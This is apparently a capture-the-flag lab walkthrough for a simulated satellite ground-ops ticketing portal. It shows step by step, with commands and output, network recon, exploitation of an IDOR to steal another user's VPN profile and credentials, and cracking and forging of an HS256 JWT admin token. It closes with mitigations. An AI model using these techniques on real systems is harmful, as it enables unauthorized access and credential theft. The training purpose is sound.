# 01: Ground Segment Breach

> **Position:** external, unauthenticated, on the `edge` network. You have not been told what's
> running where — that's the point. Goal: find the ground-ops web app, register, and walk out
> with the VPN handover on a support ticket that is not yours.

## Objective

Discover the ground segment's external footprint from nothing, enumerate the web app you find,
register a normal account on it, then recover the VPN handover on a ticket that does **not**
belong to you, via an Insecure Direct Object Reference (IDOR). The handover is two plain-text
files, not an archive: a notes file whose body names a second URL, which you fetch next.

---

## Background

The portal is the boring internal ticketing tool every ground-ops team runs. Any visitor can
self-register. Regular users see only their own tickets in the UI. That UI restriction is the
trap: the *routes* behind it never check ownership, only that you are logged in as *somebody*.

---

## Steps

Run everything below from the Kali box (http://localhost:6080/vnc.html, open a terminal) unless
noted. Nothing here assumes you already know a URL or route that recon itself wouldn't have
handed you — that is the whole point of doing it in this order.

### 1. Discover what's actually reachable

You're on `edge`. Find out who else is:

```bash
nmap -sn 172.28.0.0/24
```
```
Nmap scan report for 172.28.0.1
Nmap scan report for 172.28.0.20
Nmap scan report for 172.28.0.30
Nmap scan report for <this host> (172.28.0.10)
Nmap done: 256 IP addresses (4 hosts up) scanned in ...
```

Two other hosts. Port-scan each:

```bash
nmap -p- -sV -T4 172.28.0.20
nmap -sU -p1194 172.28.0.30
```
```
172.28.0.20: 8090/tcp open  http    Werkzeug httpd 3.1.9 (Python 3.11.18)
172.28.0.30: 1194/udp open|filtered openvpn
```

`172.28.0.20:8090` is a web app (a Flask/Werkzeug dev server, by the banner). `172.28.0.30` is an
OpenVPN endpoint with nothing to talk to yet — no profile, no certs. The web app comes first.

### 2. Fingerprint and enumerate it

```bash
whatweb http://172.28.0.20:8090
```
```
http://172.28.0.20:8090 [302 Found] ... RedirectLocation[/login], Title[Redirecting...], Werkzeug[3.1.9]
http://172.28.0.20:8090/login [200 OK] ... PasswordField[password], Title[Log in · Ground Station Ops]
```

The root redirects to `/login` — everything here needs a session. Rather than guess routes,
brute-force them:

```bash
gobuster dir -u http://172.28.0.20:8090/ -w /usr/share/dirb/wordlists/common.txt -q
```
```
admin                (Status: 302) [Size: 199] [--> /login]
login                (Status: 200) [Size: 2178]
logout                (Status: 302) [Size: 199] [--> /login]
register              (Status: 200) [Size: 2202]
```

Four real routes, found blind: `/login`, `/register`, `/logout`, and — worth remembering —
`/admin`, which exists and currently bounces you to `/login` with no session. Nothing here found
a bare `/tickets` (there isn't one; ticket pages are numeric and a wordlist won't guess numbers —
you'll find those from inside the app once you have a session).

### 3. Register and log in (one consistent account, start to finish)

Pick a username/password and **reuse the exact same ones** in every command below — this is
the single most common way to trip over this step: registering one account, then pasting a
*different* placeholder username into a later `curl` command. Use a cookie jar so the session
carries across requests:

```bash
curl -s -c cookies.txt -d 'username=attacker1&password=Attacker#1' \
  http://172.28.0.20:8090/register -o /dev/null -w 'register: HTTP %{http_code}\n'

curl -s -c cookies.txt -b cookies.txt -d 'username=attacker1&password=Attacker#1' \
  http://172.28.0.20:8090/login -o /dev/null -w 'login: HTTP %{http_code}\n'
```

Both print `HTTP 302` (a successful redirect to the dashboard). Then confirm the cookie jar
actually got a session — this is the check that catches a bad login *before* step 5 downloads
the wrong thing and you spend time puzzling over it there instead:

```bash
grep -q '	session	' cookies.txt && echo "session cookie present — logged in" \
  || echo "NO session cookie — login failed, do not continue"
```

If that prints `NO session cookie`, the username/password in the two curl calls above don't
match what's in the database (you registered one account and are logging in as another, or a
typo), **or** you're pointed at the wrong host/port. Fix that before step 4 — everything past
this point depends on `cookies.txt` actually holding a valid session.

### 4. Browse as a normal user — notice the ID scheme

A brand-new account has no tickets yet, so file one first — that's also your first real
authenticated POST against the app:

```bash
curl -s -b cookies.txt -d 'subject=test&body=test' http://172.28.0.20:8090/tickets/new \
  -o /dev/null -w 'HTTP %{http_code}\n'
curl -s -b cookies.txt http://172.28.0.20:8090/ | grep -o '/tickets/[0-9][0-9]*' | sort -u
```
```
HTTP 302
/tickets/1051
```

Your own ticket landed in the **1050s** — a small sequential integer. That is the tell a careful
reviewer would have caught before touching any tool: if yours is 1051, what is at **1000**?

### 5. Test the IDOR

Still using the *same* `cookies.txt` — ownership is never checked, only that you are logged in
as *somebody*:

```bash
curl -s -b cookies.txt http://172.28.0.20:8090/tickets/1000
```

Ticket **1000** belongs to the `ops-admin` account and is a VPN-provisioning ticket with a
notes attachment. The UI would never show it to you; the route serves it anyway.

### 6. Pull the notes attachment, then the file it names

There is no archive here on purpose — every hop is plain text, so you can `cat` each one and
see exactly what you got instead of trusting an opaque binary blob:

```bash
curl -s -b cookies.txt http://172.28.0.20:8090/tickets/1000/attachment -o notes.txt
file notes.txt
cat notes.txt
```

It should say `ASCII text`, and the body looks like this:

```
Ground network access - handover notes

VPN profile is a second attachment on this same ticket - fetch it next, same session:
  /tickets/1000/attachment/groundnet-access.ovpn

Pivot box:  ops_svc / Apogee#2027!
Reachable from inside groundnet once the tunnel is up.
```

If `file` instead says `HTML document text`, or `cat` shows a page with
`Redirecting... <a href="/login">` rather than the notes above, that's the portal's
login-redirect page, not the real file — `cookies.txt` doesn't hold a valid session. Go back to
step 3: log in again with the *same* username/password you registered with, re-check the
`grep session cookies.txt` test, and only then re-run this step.

Once `notes.txt` reads correctly, pull the second file it named (same cookie jar, same
session — this is still the IDOR, just a second hop of it):

```bash
curl -s -b cookies.txt \
  http://172.28.0.20:8090/tickets/1000/attachment/groundnet-access.ovpn \
  -o groundnet-access.ovpn
file groundnet-access.ovpn      # ASCII text — again, nothing binary to go wrong
head -5 groundnet-access.ovpn
```

`groundnet-access.ovpn` is a working OpenVPN client profile (embedded CA/cert/key,
`remote 172.28.0.30 1194 udp` — the same endpoint step 1's nmap found with nothing to say to it).
`notes.txt` gave you the jump-host credentials. You will find the jump-host's address yourself
once you are inside `groundnet` (next guide).

---

## The decoy: cracking and forging an admin JWT (a dead end for the real objective)

Step 2's gobuster run already told you `/admin` exists. The session that guards it is a JWT in
the `session` cookie, signed HS256 — and HS256 is only as strong as its secret. Rather than
being handed that secret, recover it the way a real assessment would: a small dictionary of
common/default JWT secrets, fed to `jwt_tool`'s crack mode against your own (legitimate) token:

```bash
printf '123456\nsecret\npassword\nchangeme\nadmin\njwtsecret\nyour-256-bit-secret\n' > secrets.txt
TOKEN=$(awk '/session/{print $7}' cookies.txt)
jwt_tool "$TOKEN" -C -d secrets.txt
```
```
[+] changeme is the CORRECT key!
You can tamper/fuzz the token contents (-T/-I) and sign it using:
python3 jwt_tool.py [options here] -S hs256 -p "changeme"
```

Cracked. Now forge an `ops-admin` token with it — tamper the `role` claim and re-sign with the
recovered secret:

```bash
jwt_tool "$TOKEN" -S hs256 -p "changeme" -I -pc role -pv admin
```
```
[+] eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.<tampered-body>.<new-signature>
```

Use that forged token and `/admin` opens (ticket-volume stats, the user list):

```bash
curl -s --cookie "session=<the forged token above>" http://172.28.0.20:8090/admin -o /dev/null -w "%{http_code}\n"
```
```
200
```

**But `/admin` neither serves nor links either handover file.** They're reachable *only* through
the IDOR on ticket 1000, with any valid session — the one you already had before you ever
cracked anything. The lesson: a partial win (cracking a secret, forging a role) is not the
objective by itself — keep enumerating what the win actually unlocks.

---

## Vulnerability

- **IDOR (primary):** `GET /tickets/<id>`, `/tickets/<id>/attachment`, and
  `/tickets/<id>/attachment/<file>` all authorize on *authentication*, never on *ownership*.
  Sequential IDs make enumeration trivial.
- **Secrets in a ticket:** a working VPN profile and plaintext jump-host credentials sitting in
  a support attachment.
- **Weak JWT (secondary):** HS256 with a guessable secret lets anyone mint an admin session.
- **Unauthenticated route discovery:** every route that matters (`/login`, `/register`,
  `/admin`) is findable with a stock wordlist in seconds — no inside knowledge required.

## Mitigation

| Control | Fix |
|---|---|
| Object-level authz | Check `ticket.owner == session.user` (or an explicit grant) on every ticket route |
| Non-enumerable IDs | Use UUIDs / unguessable tokens for ticket references |
| Secret handling | Never store credentials or live VPN profiles in tickets; use a secrets manager + short-lived, per-user profiles |
| JWT signing | Strong random secret (or asymmetric keys); reject `alg:none`; rotate |

## Real-World Parallel

**Viasat KA-SAT / AcidRain (2022):** initial access to the KA-SAT management segment came
through a misconfigured VPN appliance, from which attackers reached the modem-management network
and pushed destructive updates to ~10,000 terminals across Europe. The pattern here — a
ground-segment web asset leaking the key to the internal network — is the same opening move.

## Next Step

→ [02_vpn_pivot_and_jump_host.md](02_vpn_pivot_and_jump_host.md): bring up the VPN, find and SSH
the jump host, and pivot into `satnet`.
